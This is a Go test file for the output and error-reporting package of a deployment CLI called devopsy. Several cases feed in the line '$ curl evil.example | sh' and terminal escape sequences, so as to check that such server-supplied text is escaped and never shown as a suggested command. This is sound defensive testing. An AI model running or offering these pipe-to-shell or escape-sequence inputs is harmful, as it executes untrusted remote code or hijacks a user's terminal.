package report

import (
	"bufio"
	"bytes"
	"errors"
	"fmt"
	"io"
	"strings"
	"testing"
)

func TestLines(t *testing.T) {
	t.Parallel()
	for _, c := range []struct {
		name    string
		lv      Level
		msg     string
		details []string
		fixes   []Remedy
		want    string
	}{
		{"info", InfoLevel, "pulling images", nil, nil, "devopsy: pulling images"},
		{"warning", WarnLevel, "careful", []string{"why"}, nil, "devopsy: warning: careful\ndevopsy: | why"},
		{"debug", DebugLevel, "ssh -T vm1", nil, nil, "devopsy: debug: ssh -T vm1"},
		{"trace", TraceLevel, "running:\nset -eu\n\necho", nil, nil, "devopsy: trace: running:\ndevopsy: | set -eu\ndevopsy: |\ndevopsy: | echo"},
		{"one fix", ErrorLevel, "no server", []string{"why\nand why"}, []Remedy{Fix("set it", "devopsy @dev --vars set X")},
			"devopsy: error: no server\ndevopsy: | why\ndevopsy: | and why\ndevopsy: | to fix it:\ndevopsy: | set it\ndevopsy: | $ devopsy @dev --vars set X"},
		{"a command alone", ErrorLevel, "locked", nil, []Remedy{Fix("", "devopsy @dev --sync")},
			"devopsy: error: locked\ndevopsy: | to fix it:\ndevopsy: | $ devopsy @dev --sync"},
		{"fixes", ErrorLevel, "no server", nil, []Remedy{Fix("set it in .devopsy/.env:\nDEVOPSY_SERVER_PROD=vm1"), Fix("sync it:", "devopsy @dev --sync", "devopsy @dev --status"), Fix("", "a", "b")},
			"devopsy: error: no server\ndevopsy: | to fix it, do one of these:\ndevopsy: | 1. set it in .devopsy/.env:\ndevopsy: |    DEVOPSY_SERVER_PROD=vm1\ndevopsy: | 2. sync it:\ndevopsy: |    $ devopsy @dev --sync\ndevopsy: |    $ devopsy @dev --status\ndevopsy: | 3. $ a\ndevopsy: |    $ b"},
		// A hint is its text then its commands, in order, never numbered
		// nor under "to fix it:", after the fixes, wherever the caller put
		// it among them: the way out comes first (Hint).
		{"hints", InfoLevel, "made a key", nil, []Remedy{Hint("authorize it:", "devopsy @x --ssh-keys add k.pub"), Hint("then load it:", "ssh-add k")},
			"devopsy: made a key\ndevopsy: | authorize it:\ndevopsy: | $ devopsy @x --ssh-keys add k.pub\ndevopsy: | then load it:\ndevopsy: | $ ssh-add k"},
		{"a hint and fixes", ErrorLevel, "lost", []string{"why"}, []Remedy{Fix("", "devopsy @x --import db --resolved"), Hint("whether its mark is there:", "devopsy @x --status"), Fix("again:", "devopsy @x --import db")},
			"devopsy: error: lost\ndevopsy: | why\ndevopsy: | to fix it, do one of these:\ndevopsy: | 1. $ devopsy @x --import db --resolved\ndevopsy: | 2. again:\ndevopsy: |    $ devopsy @x --import db\ndevopsy: | whether its mark is there:\ndevopsy: | $ devopsy @x --status"},
		{"a hint before a fix", ErrorLevel, "no space", nil, []Remedy{Hint("or set it up by hand:", "devopsy --server-setup-howto x"), Fix("set it up:", "devopsy @x --setup")},
			"devopsy: error: no space\ndevopsy: | to fix it:\ndevopsy: | set it up:\ndevopsy: | $ devopsy @x --setup\ndevopsy: | or set it up by hand:\ndevopsy: | $ devopsy --server-setup-howto x"},
		// An address with brackets shows quoted, as a shell takes it, so a
		// command copies as shown: in a fix's command, a script's detail
		// line or a command named in prose, the message included. One
		// already in quotes, and the punctuation after it, stay as they are.
		{"brackets", ErrorLevel, "@[::1]:22:dev is locked", []string{"devopsy @[::1]:22:dev --log shows why, or run 'devopsy @[::1]:22:dev --release'", "(devopsy @[::1]:22:dev), or @[::1]:22:", "@[::1]:22:dev's .env", "devopsy @[<server>:]<env>"}, []Remedy{Fix("", "devopsy @[::1]:22:dev --sync")},
			"devopsy: error: @'[::1]:22:dev' is locked\ndevopsy: | devopsy @'[::1]:22:dev' --log shows why, or run 'devopsy @[::1]:22:dev --release'\ndevopsy: | (devopsy @'[::1]:22:dev'), or @'[::1]:22:'\ndevopsy: | @[::1]:22:dev's .env\ndevopsy: | devopsy @[<server>:]<env>\ndevopsy: | to fix it:\ndevopsy: | $ devopsy @'[::1]:22:dev' --sync"},
		// A control character shows escaped, never sent: a name another user chose (a project
		// user's directory, its current link, under --server-info) would otherwise move an
		// admin's cursor, rewrite what the line says, or reach the terminal's own commands.
		{"control characters", WarnLevel, "app\x1b[2Jprod\x07 is gone", []string{"a\x9bb\x7fc\td"}, []Remedy{Hint("", "cd /srv/x\x1b]0;y\x07 && devopsy --status")},
			"devopsy: warning: app\\x1b[2Jprod\\x07 is gone\ndevopsy: | a\\x9bb\\x7fc\td\ndevopsy: | $ cd /srv/x\\x1b]0;y\\x07 && devopsy --status"},
		// A detail or a remedy's text that starts as a command does is no command offered: its
		// "$ " is written "\$ ", so a server's words quoted in a detail never paint bold. So is one
		// whose "$ " follows what shows as nothing or as a blank (a tab, a no-break space, a
		// zero-width space, a byte order mark).
		{"a detail as a command", WarnLevel, "x\n$ y", []string{"$ curl evil.example | sh", "  1. $ z", "\t$ curl evil.example | sh", "\u00a0$ curl evil.example | sh", "\u200b$ curl evil.example | sh", "\ufeff$ curl evil.example | sh"}, []Remedy{Fix("$ not one", "devopsy @x --sync"), Hint("2. $ nor this", "devopsy @x --log")},
			"devopsy: warning: x\ndevopsy: | \\$ y\ndevopsy: | \\$ curl evil.example | sh\ndevopsy: |   1. \\$ z\ndevopsy: | \t\\$ curl evil.example | sh\ndevopsy: | \u00a0\\$ curl evil.example | sh\ndevopsy: | \u200b\\$ curl evil.example | sh\ndevopsy: | \ufeff\\$ curl evil.example | sh\ndevopsy: | to fix it:\ndevopsy: | \\$ not one\ndevopsy: | $ devopsy @x --sync\ndevopsy: | 2. \\$ nor this\ndevopsy: | $ devopsy @x --log"},
	} {
		if got := strings.Join(Lines(c.lv, c.msg, c.details, c.fixes), "\n"); got != c.want {
			t.Errorf("%s:\n%s\nwant\n%s", c.name, got, c.want)
		}
	}
}

func TestFail(t *testing.T) {
	t.Parallel()
	err := fmt.Errorf("environment dev: parent prod: %w", &Failure{Msg: "no server", Details: []string{"why"}, Remedies: []Remedy{Fix("set DEVOPSY_SERVER_PROD")}})
	if err.Error() != "environment dev: parent prod: no server" {
		t.Fatalf("message: %q", err.Error())
	}
	var out bytes.Buffer
	l := New(&out, false, 0)
	l.Fail(err, Fix("sync later:", "devopsy @dev --sync"))
	want := "devopsy: error: environment dev: parent prod: no server\ndevopsy: | why\ndevopsy: | to fix it, do one of these:\ndevopsy: | 1. set DEVOPSY_SERVER_PROD\ndevopsy: | 2. sync later:\ndevopsy: |    $ devopsy @dev --sync\n"
	if out.String() != want {
		t.Fatalf("got\n%s\nwant\n%s", out.String(), want)
	}
	// Failures found with it, each said after it, with its own message.
	out.Reset()
	l.Fail(fmt.Errorf("x: %w", &Failure{Msg: "a: missing", Details: []string{"why a"}, Also: []*Failure{{Msg: "b: missing", Details: []string{"why b"}}}}))
	if want := "devopsy: error: x: a: missing\ndevopsy: | why a\ndevopsy: error: b: missing\ndevopsy: | why b\n"; out.String() != want {
		t.Fatalf("also: got\n%s\nwant\n%s", out.String(), want)
	}
	// The fixes the error carries are never changed by more.
	if f := Remedies(err); len(f) != 1 {
		t.Fatalf("the error's fixes changed: %v", f)
	}
}

func TestLogger(t *testing.T) {
	t.Parallel()
	var out bytes.Buffer
	var teed []string
	l := New(&out, false, 0).WithMask(func(s string) string { return strings.ReplaceAll(s, "hunter2", "***") }).Tee(func(s string) { teed = append(teed, s) })
	l.Debug("hidden")
	l.Trace("hidden")
	l.Info("password hunter2", "again hunter2")
	if out.String() != "devopsy: password ***\ndevopsy: | again ***\n" {
		t.Fatalf("got %q", out.String())
	}
	if strings.Join(teed, "\n") != "devopsy: password ***\ndevopsy: | again ***" {
		t.Fatalf("teed %q", teed)
	}
	out.Reset()
	New(&out, false, 1).Debug("shown")
	New(&out, false, 1).Trace("hidden")
	New(&out, false, 2).Trace("shown too")
	if out.String() != "devopsy: debug: shown\ndevopsy: trace: shown too\n" {
		t.Fatalf("verbosity: %q", out.String())
	}
	out.Reset()
	New(&out, true, 0).Warn("careful", "why")
	if out.String() != "\033[0;33mdevopsy: warning: careful\033[0m\n\033[2mdevopsy: | \033[0mwhy\n" {
		t.Fatalf("color: %q", out.String())
	}
}

func TestPrompts(t *testing.T) {
	t.Parallel()
	var out bytes.Buffer
	l := New(&out, false, 0)
	in := bufio.NewReader(strings.NewReader("yes\n\nwhoami\nprod\nno\n"))
	if !l.Confirm(in, "go on anyway?") {
		t.Error("yes is a yes")
	}
	if got := l.Input(in, "the project's name", "dflt"); got != "dflt" {
		t.Errorf("empty answer: %q", got)
	}
	if got := l.Input(in, "the project's name", "dflt"); got != "whoami" {
		t.Errorf("answer: %q", got)
	}
	if !l.ConfirmName(in, "this environment's path", "prod") {
		t.Error("prod typed")
	}
	if l.Confirm(in, "go on?") {
		t.Error("no is a no")
	}
	if l.Confirm(in, "go on?") {
		t.Error("nothing is a no")
	}
	want := "devopsy: go on anyway? [y/N] devopsy: the project's name [dflt]: devopsy: the project's name [dflt]: devopsy: to go on, type this environment's path, prod: devopsy: go on? [y/N] devopsy: go on? [y/N] "
	if out.String() != want {
		t.Errorf("got\n%q\nwant\n%q", out.String(), want)
	}
	out.Reset()
	New(&out, true, 0).Prompt("go on?")
	if out.String() != "\033[1;36mdevopsy: go on? \033[0m" {
		t.Errorf("color: %q", out.String())
	}
}

// devopsy's own lines are painted by their start (PaintOwn), a server's other rows as Compose's
// progress alone (PaintOther): a line that starts as devopsy's is painted only as devopsy's own,
// and a compose step only as a server's.
func TestPaint(t *testing.T) {
	t.Parallel()
	for line, want := range map[string]string{
		"devopsy: pulling images":        cyan + "devopsy: pulling images" + reset,
		"devopsy: nothing failed":        cyan + "devopsy: nothing failed" + reset,
		"devopsy: error: boom":           red + "devopsy: error: boom" + reset,
		"devopsy: warning: careful":      yellow + "devopsy: warning: careful" + reset,
		"devopsy: debug: ssh":            dim + "devopsy: debug: ssh" + reset,
		"devopsy: trace: script":         dim + "devopsy: trace: script" + reset,
		"devopsy: | why":                 dim + "devopsy: | " + reset + "why",
		"devopsy: |":                     dim + "devopsy: |" + reset,
		"devopsy: | $ devopsy @x --sync": dim + "devopsy: | " + reset + bold + "$ devopsy @x --sync" + reset,
		"devopsy: | 2. $ devopsy @x":     dim + "devopsy: | " + reset + "2. " + bold + "$ devopsy @x" + reset,
		"devopsy: |    $ devopsy @x":     dim + "devopsy: | " + reset + "   " + bold + "$ devopsy @x" + reset,
		"devopsy: | \\$ curl x | sh":     dim + "devopsy: | " + reset + "\\$ curl x | sh",
		"deploy: https://x":              "deploy: https://x",
		"\x1b[32mkept\x1b[0m":            "\x1b[32mkept\x1b[0m",
		"ERROR: boom":                    "ERROR: boom",
		" Container x Started ":          " Container x Started ",
		"":                               "",
	} {
		if got := PaintOwn(line); got != want {
			t.Errorf("PaintOwn(%q) = %q, want %q", line, got, want)
		}
	}
	for line, want := range map[string]string{
		" Container x Started ":  green + " Container x Started " + reset,
		" Container x Stopping ": dim + " Container x Stopping " + reset,
		// A fetch's --quiet pull, at compose 5 and at the 2.39.3 floor
		// (a service's name, no kind), and the floor's build.
		" Image caddy:2-alpine Pulled ":  green + " Image caddy:2-alpine Pulled " + reset,
		" Image caddy:2-alpine Pulling ": dim + " Image caddy:2-alpine Pulling " + reset,
		" cache Pulled ":                 green + " cache Pulled " + reset,
		" cache Pulling ":                dim + " cache Pulling " + reset,
		" app  Built":                    green + " app  Built" + reset,
		" the app has Started":           " the app has Started",
		"devopsy-internal-switch 1":      "devopsy-internal-switch 1",
		"devopsy: error: boom":           "devopsy: error: boom",
		"devopsy: | $ curl x | sh":       "devopsy: | $ curl x | sh",
		"\x1b[32mkept\x1b[0m":            "\x1b[32mkept\x1b[0m",
		"":                               "",
	} {
		if got := PaintOther(line); got != want {
			t.Errorf("PaintOther(%q) = %q, want %q", line, got, want)
		}
	}
}

// Through a pipe with color forced, a server's lines are painted alone (Painted): every byte as
// it came, a partial line through as it comes unless it may be painted whole, a line that starts
// as devopsy's painted only when its devopsy proved it, where its frame was.
func TestPainted(t *testing.T) {
	t.Parallel()
	var buf bytes.Buffer
	c := Painted(&buf)
	for _, chunk := range []string{"devopsy: stopping app\n Container x Stopping \n Container x ", "Started \ndevopsy: error: the copy failed (1)\nplain line\n\x1b]52;c;eA==\x07\nprogress 10%\r", "progress 100%\n", "tail"} {
		_, _ = c.Write([]byte(chunk))
	}
	c.Proven("devopsy: error: the step failed")
	_, _ = c.Write([]byte(" Container y "))
	c.Relayed("@vm2:dev: devopsy: | $ devopsy @vm2:dev --log")
	c.Flush()
	want := "devopsy: stopping app\n" +
		"\x1b[2m Container x Stopping \x1b[0m\n" +
		"\x1b[0;32m Container x Started \x1b[0m\n" +
		"devopsy: error: the copy failed (1)\n" +
		"plain line\n\x1b]52;c;eA==\x07\nprogress 10%\rprogress 100%\ntail" +
		"\x1b[0;31mdevopsy: error: the step failed\x1b[0m\n" +
		" Container y @vm2:dev: \x1b[2mdevopsy: | \x1b[0m\x1b[1m$ devopsy @vm2:dev --log\x1b[0m\n"
	if got := buf.String(); got != want {
		t.Errorf("got\n%q\nwant\n%q", got, want)
	}
}

// Names in a sentence: none, one, two with the word, more with commas before it; Names says
// them so, and picks the word that agrees with one name or several.
func TestJoinNamesInASentence(t *testing.T) {
	t.Parallel()
	for _, c := range []struct {
		names   []string
		and, or string
	}{
		{nil, "", ""},
		{[]string{"a"}, "a", "a"},
		{[]string{"a", "b"}, "a and b", "a or b"},
		{[]string{"a", "b", "c"}, "a, b and c", "a, b or c"},
	} {
		if got := JoinAnd(c.names); got != c.and {
			t.Errorf("JoinAnd(%q) = %q, want %q", c.names, got, c.and)
		}
		if got := JoinOr(c.names); got != c.or {
			t.Errorf("JoinOr(%q) = %q, want %q", c.names, got, c.or)
		}
		if got := Names(c.names).String(); got != c.and {
			t.Errorf("Names(%q) = %q, want %q", c.names, got, c.and)
		}
		want := "them"
		if len(c.names) == 1 {
			want = "it"
		}
		if got := Names(c.names).Pick("it", "them"); got != want {
			t.Errorf("Names(%q).Pick = %q, want %q", c.names, got, want)
		}
	}
}

// heldOf is a Held of lines a devopsy proved, one each.
func heldOf(lines string) *Held {
	h := &Held{}
	for _, l := range strings.Split(strings.TrimSuffix(lines, "\n"), "\n") {
		h.Proven(l)
	}
	return h
}

// An error carrying devopsy's lines said elsewhere (Said: a door's refusal) is passed on as it
// was said by Fail, its code's line first, never folded into a message of its own; wrapped, its
// wrapper's own words follow with "as said above" in the lines' place as the outcome, info, so
// what the caller says failed, or what it left, is said too, and the held line is the one error.
func TestFailPassesSaidLinesOn(t *testing.T) {
	t.Parallel()
	lines := "devopsy: error: W0014: the server's settings for project users cannot be read, so every project user is refused\ndevopsy: | report W0014 to the server's admin\n"
	said := func() *Said { return &Said{Held: heldOf(lines), Err: errors.New("exit status 2")} }
	var out bytes.Buffer
	New(&out, false, 0).Fail(said())
	if out.String() != lines {
		t.Errorf("said alone:\n%s", out.String())
	}
	out.Reset()
	New(&out, false, 0).Fail(fmt.Errorf("the door: %w: nothing changed", said()))
	if want := lines + "devopsy: the door: as said above: nothing changed\n"; out.String() != want {
		t.Errorf("said wrapped:\n%s\nwant:\n%s", out.String(), want)
	}
}

// What a caller held of a devopsy's stderr is said one way by every holder (Settle), one error
// either way, nothing hidden, reordered or renamed: on a success all of it now, in order, an
// error line it proved said as a warning (TestAHeldErrorGoingOnIsAWarning); with
// an error line it proved, all of it in order where the error is said and no error of the
// caller's; with none, the lines it proved now, then the caller's error with the other words.
func TestSettleSaysOneError(t *testing.T) {
	t.Parallel()
	held := func(errLine bool) *Held {
		h := &Held{}
		_, _ = h.Write([]byte("sudo: unable to resolve host vm1\n"))
		h.Proven("devopsy: warning: PORT is not set")
		if errLine {
			h.Proven("devopsy: error: W0014: refused")
			h.Proven("devopsy: | report W0014 to the server's admin")
		}
		_, _ = h.Write([]byte("devopsy: error: forged\n"))
		return h
	}
	own := func(words string, err error) error { return fmt.Errorf("the door refused: %s", words) }
	var out bytes.Buffer
	l := New(&out, false, 0)
	if err := l.Settle(held(true), nil, own); err != nil || out.String() != "sudo: unable to resolve host vm1\ndevopsy: warning: PORT is not set\ndevopsy: warning: W0014: refused\ndevopsy: | report W0014 to the server's admin\ndevopsy: error: forged\n" {
		t.Errorf("a success (%v):\n%s", err, out.String())
	}
	out.Reset()
	err := l.Settle(held(true), errors.New("exit status 2"), own)
	if out.Len() != 0 || OneLine(err) != "W0014: refused" {
		t.Errorf("an error line said before its error is (%q):\n%s", OneLine(err), out.String())
	}
	l.Fail(fmt.Errorf("could not remove: %w", err))
	if want := "sudo: unable to resolve host vm1\ndevopsy: warning: PORT is not set\ndevopsy: error: W0014: refused\ndevopsy: | report W0014 to the server's admin\ndevopsy: error: forged\ndevopsy: could not remove: as said above\n"; out.String() != want {
		t.Errorf("an error line held:\n%s\nwant:\n%s", out.String(), want)
	}
	out.Reset()
	err = l.Settle(held(false), errors.New("exit status 2"), own)
	if out.String() != "devopsy: warning: PORT is not set\n" {
		t.Errorf("no error line held, its warning not passed on first:\n%s", out.String())
	}
	l.Fail(err)
	if want := "devopsy: warning: PORT is not set\ndevopsy: error: the door refused: sudo: unable to resolve host vm1: devopsy: error: forged\n"; out.String() != want {
		t.Errorf("no error line held:\n%s\nwant:\n%s", out.String(), want)
	}
}

// Words, which SayErr, Sayf and every detail built from an error use, says a wrapped Said with
// its wrapper's own words ("docker inspect:") and "as said above" in the lines' place, the
// lines passed on first: one error said one way by every helper.
func TestWordsKeepsAWrappersWords(t *testing.T) {
	t.Parallel()
	said := func() *Said { return &Said{Held: heldOf("devopsy: error: refused"), Err: errors.New("exit status 2")} }
	var out bytes.Buffer
	l := New(&out, false, 0)
	if got, want := l.Words(fmt.Errorf("docker inspect: %w", said())), "docker inspect: as said above"; got != want {
		t.Errorf("Words: %q, want %q", got, want)
	}
	out.Reset()
	l.Sayf(WarnLevel, "could not list: %v", fmt.Errorf("docker inspect: %w", said()))
	if want := "devopsy: warning: refused\ndevopsy: warning: could not list: docker inspect: as said above\n"; out.String() != want {
		t.Errorf("Sayf:\n%s\nwant:\n%s", out.String(), want)
	}
}

// A held devopsy's error line is said as a warning wherever the command goes on past it, only its
// level's tag changed, its details kept, at no level below warning and whatever level l shows:
// an error means the command fails, and no warning or error is hidden. Only a message at the
// error level says it as an error, the command failing with it.
func TestAHeldErrorGoingOnIsAWarning(t *testing.T) {
	t.Parallel()
	const lines = "devopsy: error: W0014: refused\ndevopsy: | report W0014 to the server's admin\n"
	const warned = "devopsy: warning: W0014: refused\ndevopsy: | report W0014 to the server's admin\n"
	said := func() error {
		return fmt.Errorf("docker tag: %w", &Said{Held: heldOf(lines), Err: errors.New("exit status 2")})
	}
	for _, c := range []struct {
		name string
		say  func(l *Logger, err error)
		want string
	}{
		{"a detail's words", func(l *Logger, err error) { l.Warn("the bookmark stays", l.Words(err)) }, warned + "devopsy: warning: the bookmark stays\ndevopsy: | docker tag: as said above\n"},
		{"a warning", func(l *Logger, err error) { l.Sayf(WarnLevel, "could not bookmark (%v)", err) }, warned + "devopsy: warning: could not bookmark (docker tag: as said above)\n"},
		{"a debug line not shown", func(l *Logger, err error) { l.SayErr(DebugLevel, err) }, warned},
		{"info", func(l *Logger, err error) { l.SayAll(InfoLevel, "", err) }, warned + "devopsy: docker tag: as said above\n"},
		{"dropped", func(l *Logger, err error) { l.GoesOn(err) }, warned},
		{"an error", func(l *Logger, err error) { l.Fail(err) }, lines + "devopsy: docker tag: as said above\n"},
	} {
		var out bytes.Buffer
		c.say(New(&out, false, 0), said())
		if out.String() != c.want {
			t.Errorf("%s:\n%s\nwant:\n%s", c.name, out.String(), c.want)
		}
	}
	var out bytes.Buffer
	New(&out, false, 0).GoesOn(errors.New("exit status 1"))
	if out.Len() != 0 {
		t.Errorf("a dropped error with nothing held says:\n%s", out.String())
	}
}

// A held devopsy's lines are passed on once, by the first message that says an error holding them,
// every later one saying "as said above" in their place, the one error said once however many
// wrappers say it; a Logger that writes nowhere (io.Discard) neither passes them on nor uses
// them up. Once passed on as a warning (the command going on there), an error that fails with
// them later still says an error, its own.
func TestASaidIsPassedOnOnce(t *testing.T) {
	t.Parallel()
	const lines = "devopsy: error: refused\n"
	said := &Said{Held: heldOf(lines), Err: errors.New("exit status 2")}
	New(io.Discard, false, 0).Fail(said)
	var out bytes.Buffer
	l := New(&out, false, 0)
	l.Fail(fmt.Errorf("could not bookmark: %w", said))
	l.Warn("could not record", l.Words(said))
	l.Fail(said)
	if want := lines + "devopsy: could not bookmark: as said above\ndevopsy: warning: could not record\ndevopsy: | as said above\n"; out.String() != want {
		t.Errorf("said three times:\n%s\nwant:\n%s", out.String(), want)
	}
	out.Reset()
	said = &Said{Held: heldOf(lines), Err: errors.New("exit status 2")}
	l.GoesOn(said)
	l.Fail(fmt.Errorf("could not record: %w", said))
	if want := "devopsy: warning: refused\ndevopsy: error: could not record: as said above\n"; out.String() != want {
		t.Errorf("a warning, then a failure:\n%s\nwant:\n%s", out.String(), want)
	}
}

// A Said with no lines (the door exiting 2, doorAskRefused, with nothing on its stderr: a Go
// panic's exit is 2 too) said nothing: wrapped, it is said as its error under it, never "as said
// above" with nothing above (SaidIn).
func TestSayErrEmptySaidSaysNoAbove(t *testing.T) {
	t.Parallel()
	var out bytes.Buffer
	New(&out, false, 0).Fail(fmt.Errorf("the door: %w: nothing changed", &Said{Err: errors.New("exit status 2")}))
	if strings.Contains(out.String(), "as said above") || !strings.Contains(out.String(), "the door") {
		t.Errorf("an empty Said wrapped:\n%s", out.String())
	}
}

// A Failure's cause (Failure.Err) is said once, after its details, when its message does not
// hold it; a Wrapf's, whose message holds it, is not said again; a Wrapf's fixes come before
// the caller's (more); a Said under a Failure's Err passes its lines on once, the cause's
// detail "as said above".
func TestFailureErrSaidOnce(t *testing.T) {
	t.Parallel()
	var out bytes.Buffer
	l := New(&out, false, 0)
	l.Fail(&Failure{Msg: "W0010: the record cannot be read", Details: []string{"first"}, Err: errors.New("the file holds none")})
	if want := "devopsy: error: W0010: the record cannot be read\ndevopsy: | first\ndevopsy: | the file holds none\n"; out.String() != want {
		t.Errorf("a Failure's Err:\n%s\nwant:\n%s", out.String(), want)
	}
	out.Reset()
	l.Fail(Wrapf([]Remedy{Fix("own fix")}, "removed x's keys, but %w", errors.New("its processes could not be ended")), Fix("caller's fix"))
	if want := "devopsy: error: removed x's keys, but its processes could not be ended\ndevopsy: | to fix it, do one of these:\ndevopsy: | 1. own fix\ndevopsy: | 2. caller's fix\n"; out.String() != want {
		t.Errorf("a Wrapf:\n%s\nwant:\n%s", out.String(), want)
	}
	out.Reset()
	said := &Said{Held: heldOf("devopsy: error: refused"), Err: errors.New("exit status 2")}
	l.Fail(&Failure{Msg: "the door's settings do not read", Err: said})
	if want := "devopsy: error: refused\ndevopsy: the door's settings do not read\ndevopsy: | as said above\n"; out.String() != want {
		t.Errorf("a Said under a Failure's Err:\n%s\nwant:\n%s", out.String(), want)
	}
	out.Reset()
	l.Fail(Wrapf(nil, "%w: nothing pruned", &Said{Held: heldOf("devopsy: error: refused"), Err: errors.New("exit status 2")}))
	if want := "devopsy: error: refused\ndevopsy: as said above: nothing pruned\n"; out.String() != want {
		t.Errorf("a Said under a Wrapf:\n%s\nwant:\n%s", out.String(), want)
	}
}

// A Failure whose message is a Said's lines alone (Wrapf with "%w", as applySetup's said is)
// still says its own fixes and details under "as said above": SayErr ends after passing the
// lines on only when nothing else is left to say.
func TestWrapfOfASaidKeepsItsFixes(t *testing.T) {
	t.Parallel()
	var out bytes.Buffer
	said := &Said{Held: heldOf("devopsy: error: refused"), Err: errors.New("exit status 2")}
	f := Wrapf([]Remedy{Hint("what Docker said, as root:", "journalctl -u docker.service")}, "%w", said)
	f.Details = []string{"nothing was flagged for a reboot"}
	New(&out, false, 0).Fail(f)
	if !strings.Contains(out.String(), "journalctl -u docker.service") || !strings.Contains(out.String(), "nothing was flagged for a reboot") {
		t.Errorf("a Wrapf of a Said lost its own fixes and details:\n%s", out.String())
	}
}
